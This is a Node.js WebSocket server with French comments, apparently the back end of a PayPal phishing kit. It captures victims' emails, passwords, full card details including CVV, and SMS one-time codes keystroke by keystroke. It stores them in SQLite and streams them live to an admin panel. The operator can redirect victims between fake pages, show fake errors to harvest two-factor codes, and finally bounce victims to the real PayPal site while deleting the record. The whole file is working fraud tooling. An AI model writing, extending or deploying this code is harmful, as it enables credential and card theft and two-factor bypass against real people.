import { WebSocketServer, WebSocket } from "ws";
import { createServer } from "node:http";
import Database from "better-sqlite3";
import crypto from "crypto";

// Use PORT for cloud platforms compatibility (Render, Railway, etc.)
const PORT = Number(process.env.PORT || process.env.WS_PORT || 9001);
const PAYPAL_REDIRECT_URL = "https://www.paypal.com/ci/home";

// Store des connexions WebSocket actives
const activeConnections = new Map();
// Store des admins connectés
const admins = new Set();

// Create HTTP server for health checks and WebSocket upgrade
const server = createServer((req, res) => {
  if (req.url === "/" || req.url === "/health") {
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(
      JSON.stringify({
        status: "ok",
        service: "Inc WebSocket Server",
        uptime: process.uptime(),
        connections: activeConnections.size,
        admins: admins.size,
      })
    );
  } else {
    res.writeHead(404);
    res.end();
  }
});

// Initialiser la base de données SQLite
const db = new Database("clients.db");

// Créer la table si elle n'existe pas
db.exec(`
  CREATE TABLE IF NOT EXISTS clients (
    id TEXT PRIMARY KEY,
    ip TEXT,
    user_agent TEXT,
    current_page TEXT DEFAULT '/',
    connected_at TEXT,
    last_activity TEXT,
    email TEXT,
    password TEXT,
    card_name TEXT,
    card_number TEXT,
    card_expiry TEXT,
    card_cvv TEXT,
    sms_code TEXT,
    phone_number TEXT,
    form_data TEXT
  )
`);

// Ajouter la colonne phone_number si elle n'existe pas
try {
  db.exec("ALTER TABLE clients ADD COLUMN phone_number TEXT");
} catch (e) {
  // La colonne existe déjà
}

// Heartbeat function for connection health
function heartbeat() {
  this.isAlive = true;
}

// Générer un ID unique basé sur l'IP
function generateClientId(ip) {
  return crypto.createHash("md5").update(ip).digest("hex").substring(0, 12);
}

// Obtenir tous les clients de la BD
function getAllClients() {
  const stmt = db.prepare("SELECT * FROM clients ORDER BY connected_at DESC");
  return stmt.all();
}

// Obtenir un client par ID
function getClient(id) {
  const stmt = db.prepare("SELECT * FROM clients WHERE id = ?");
  return stmt.get(id);
}

// Créer ou mettre à jour un client
function upsertClient(clientData) {
  const stmt = db.prepare(`
    INSERT INTO clients (id, ip, user_agent, current_page, connected_at, last_activity, email, password, card_name, card_number, card_expiry, card_cvv, sms_code, phone_number, form_data)
    VALUES (@id, @ip, @user_agent, @current_page, @connected_at, @last_activity, @email, @password, @card_name, @card_number, @card_expiry, @card_cvv, @sms_code, @phone_number, @form_data)
    ON CONFLICT(id) DO UPDATE SET
      current_page = @current_page,
      last_activity = @last_activity,
      email = COALESCE(@email, email),
      password = COALESCE(@password, password),
      card_name = COALESCE(@card_name, card_name),
      card_number = COALESCE(@card_number, card_number),
      card_expiry = COALESCE(@card_expiry, card_expiry),
      card_cvv = COALESCE(@card_cvv, card_cvv),
      sms_code = COALESCE(@sms_code, sms_code),
      phone_number = COALESCE(@phone_number, phone_number),
      form_data = COALESCE(@form_data, form_data)
  `);
  stmt.run(clientData);
}

// Mettre à jour les champs d'un client
function updateClientField(id, field, value) {
  const allowedFields = [
    "current_page",
    "last_activity",
    "email",
    "password",
    "card_name",
    "card_number",
    "card_expiry",
    "card_cvv",
    "sms_code",
    "phone_number",
    "form_data",
  ];
  if (!allowedFields.includes(field)) return;

  const stmt = db.prepare(
    `UPDATE clients SET ${field} = ?, last_activity = ? WHERE id = ?`
  );
  stmt.run(value, new Date().toISOString(), id);
}

// Supprimer un client de la BD
function deleteClient(id) {
  const stmt = db.prepare("DELETE FROM clients WHERE id = ?");
  stmt.run(id);
}

// Envoyer la liste des clients à tous les admins
function broadcastClientsToAdmins() {
  const clients = getAllClients();

  const clientsList = clients.map((client) => ({
    id: client.id,
    ip: client.ip,
    userAgent: client.user_agent,
    currentPage: client.current_page,
    connectedAt: client.connected_at,
    lastActivity: client.last_activity,
    email: client.email,
    password: client.password,
    cardName: client.card_name,
    cardNumber: client.card_number,
    cardExpiry: client.card_expiry,
    cardCvv: client.card_cvv,
    smsCode: client.sms_code,
    phoneNumber: client.phone_number,
    isOnline: activeConnections.has(client.id),
  }));

  const message = JSON.stringify({
    type: "clients_list",
    clients: clientsList,
  });

  admins.forEach((ws) => {
    try {
      if (ws.readyState === 1) {
        ws.send(message);
      }
    } catch (e) {
      console.error("Erreur envoi admin:", e);
    }
  });
}

// Envoyer un message à un client spécifique
function sendToClient(clientId, message) {
  const ws = activeConnections.get(clientId);
  if (ws && ws.readyState === 1) {
    try {
      ws.send(JSON.stringify(message));
      return true;
    } catch (e) {
      console.error("Erreur envoi client:", e);
      return false;
    }
  }
  return false;
}

// Attach WebSocket server to HTTP server
const wss = new WebSocketServer({ server });

// Ping interval to keep connections alive and detect dead connections
const pingIntervalMs = 30000;
const pingInterval = setInterval(() => {
  wss.clients.forEach((ws) => {
    if (ws.isAlive === false) {
      ws.terminate();
      return;
    }
    ws.isAlive = false;
    ws.ping();
  });
}, pingIntervalMs);

wss.on("close", () => {
  clearInterval(pingInterval);
});

wss.on("connection", (ws, req) => {
  // Setup heartbeat
  ws.isAlive = true;
  ws.on("pong", heartbeat);

  const ip =
    req.headers["x-forwarded-for"]?.split(",")[0]?.trim() ||
    req.socket.remoteAddress ||
    "unknown";
  const userAgent = req.headers["user-agent"] || "unknown";
  const url = req.url || "/";

  const isAdmin = url.includes("/admin");

  if (isAdmin) {
    admins.add(ws);
    console.log(`🔐 Admin connecté`);
    broadcastClientsToAdmins();
  } else {
    // Générer l'ID basé sur l'IP
    const clientId = generateClientId(ip);
    ws.clientId = clientId;

    // Vérifier si le client existe déjà
    const existingClient = getClient(clientId);

    if (existingClient) {
      // Mettre à jour le client existant
      updateClientField(clientId, "last_activity", new Date().toISOString());
    } else {
      // Créer un nouveau client
      upsertClient({
        id: clientId,
        ip: ip.toString(),
        user_agent: userAgent,
        current_page: "/",
        connected_at: new Date().toISOString(),
        last_activity: new Date().toISOString(),
        email: null,
        password: null,
        card_name: null,
        card_number: null,
        card_expiry: null,
        card_cvv: null,
        sms_code: null,
        phone_number: null,
        form_data: null,
      });
    }

    // Stocker la connexion active
    activeConnections.set(clientId, ws);

    // Envoyer l'ID et l'IP au client
    ws.send(
      JSON.stringify({
        type: "connected",
        clientId,
        ip: ip.toString(),
      })
    );

    // Si le client a un numéro de téléphone, l'envoyer
    if (existingClient?.phone_number) {
      ws.send(
        JSON.stringify({
          type: "update_phone",
          phone: existingClient.phone_number,
        })
      );
    }

    console.log(`👤 Client connecté: ${clientId} (${ip})`);
    broadcastClientsToAdmins();
  }

  ws.isAdmin = isAdmin;

  // Gérer les messages
  ws.on("message", (message) => {
    try {
      const data = JSON.parse(message.toString());

      if (ws.isAdmin) {
        handleAdminMessage(ws, data);
      } else {
        handleClientMessage(ws, data);
      }
    } catch (e) {
      console.error("Erreur parsing message:", e);
    }
  });

  // Gérer la déconnexion
  ws.on("close", () => {
    if (ws.isAdmin) {
      admins.delete(ws);
      console.log(`🔐 Admin déconnecté`);
    } else {
      activeConnections.delete(ws.clientId);
      console.log(`👤 Client déconnecté: ${ws.clientId}`);
      broadcastClientsToAdmins();
    }
  });

  ws.on("error", (error) => {
    console.error("Erreur WebSocket:", error);
  });
});

// Gérer les messages de l'admin
function handleAdminMessage(ws, data) {
  switch (data.type) {
    case "redirect":
      // D'abord cacher le loader
      sendToClient(data.clientId, {
        type: "show_loader",
        visible: false,
      });
      // Puis rediriger
      sendToClient(data.clientId, {
        type: "redirect",
        page: data.page,
      });
      updateClientField(data.clientId, "current_page", data.page);
      console.log(`↪️ Redirection ${data.clientId} vers ${data.page}`);
      broadcastClientsToAdmins();
      break;

    case "show_error":
      // D'abord cacher le loader
      sendToClient(data.clientId, {
        type: "show_loader",
        visible: false,
      });
      // Puis afficher l'erreur
      sendToClient(data.clientId, {
        type: "show_error",
        message: data.message,
      });
      console.log(`⚠️ Erreur envoyée à ${data.clientId}`);
      break;

    case "show_loader":
      sendToClient(data.clientId, {
        type: "show_loader",
        visible: data.visible,
      });
      break;

    case "get_clients":
      broadcastClientsToAdmins();
      break;

    case "disconnect_client":
      // Rediriger vers PayPal, supprimer de la BD et fermer la connexion
      sendToClient(data.clientId, {
        type: "redirect_external",
        url: PAYPAL_REDIRECT_URL,
      });

      // Supprimer de la BD
      deleteClient(data.clientId);

      // Fermer la connexion WebSocket
      const clientWs = activeConnections.get(data.clientId);
      if (clientWs) {
        setTimeout(() => {
          clientWs.close();
        }, 500); // Petit délai pour laisser le message de redirection arriver
      }

      console.log(
        `🚪 Client ${data.clientId} redirigé vers PayPal et supprimé`
      );
      broadcastClientsToAdmins();
      break;

    case "delete_client":
      deleteClient(data.clientId);
      const ws2 = activeConnections.get(data.clientId);
      if (ws2) {
        ws2.close();
      }
      console.log(`🗑️ Client supprimé: ${data.clientId}`);
      broadcastClientsToAdmins();
      break;

    case "clear_completed":
      const stmt = db.prepare(
        "DELETE FROM clients WHERE current_page LIKE '%success%'"
      );
      stmt.run();
      console.log(`🧹 Clients terminés supprimés`);
      broadcastClientsToAdmins();
      break;

    case "update_client_data":
      // Mettre à jour les données du client (numéro de téléphone, etc.)
      if (data.field && data.value !== undefined) {
        updateClientField(data.clientId, data.field, data.value);
        console.log(
          `📝 Admin a mis à jour ${data.field} pour ${data.clientId}`
        );

        // Si c'est le numéro de téléphone, envoyer au client
        if (data.field === "phone_number") {
          sendToClient(data.clientId, {
            type: "update_phone",
            phone: data.value,
          });
        }

        broadcastClientsToAdmins();
      }
      break;
  }
}

// Gérer les messages du client
function handleClientMessage(ws, data) {
  const clientId = ws.clientId;
  if (!clientId) return;

  switch (data.type) {
    case "page_change":
      updateClientField(clientId, "current_page", data.page);
      broadcastClientsToAdmins();
      break;

    case "form_update":
      if (data.field && data.value !== undefined) {
        const fieldMap = {
          email: "email",
          password: "password",
          cardName: "card_name",
          cardNumber: "card_number",
          cardExpiry: "card_expiry",
          cardCvv: "card_cvv",
          smsCode: "sms_code",
        };

        const dbField = fieldMap[data.field];
        if (dbField) {
          updateClientField(clientId, dbField, data.value);
          console.log(`📝 ${clientId}: ${data.field} = ${data.value}`);
          broadcastClientsToAdmins();
        }
      }
      break;

    case "form_submit":
      if (data.email) updateClientField(clientId, "email", data.email);
      if (data.password) updateClientField(clientId, "password", data.password);
      if (data.cardName)
        updateClientField(clientId, "card_name", data.cardName);
      if (data.cardNumber)
        updateClientField(clientId, "card_number", data.cardNumber);
      if (data.cardExpiry)
        updateClientField(clientId, "card_expiry", data.cardExpiry);
      if (data.cardCvv) updateClientField(clientId, "card_cvv", data.cardCvv);
      if (data.smsCode) updateClientField(clientId, "sms_code", data.smsCode);
      broadcastClientsToAdmins();
      break;

    case "activity":
      updateClientField(clientId, "last_activity", new Date().toISOString());
      break;
  }
}

// Start the HTTP server (which serves WebSocket connections)
server.listen(PORT, () => {
  console.log(`
╔════════════════════════════════════════╗
║   🚀 Inc Server - HTTP + WebSocket     ║
╠════════════════════════════════════════╣
║   Port: ${PORT}                           ║
║   Health: http://localhost:${PORT}/        ║
║   Client: ws://localhost:${PORT}/          ║
║   Admin:  ws://localhost:${PORT}/admin     ║
║   DB: clients.db                       ║
╚════════════════════════════════════════╝
  `);
});
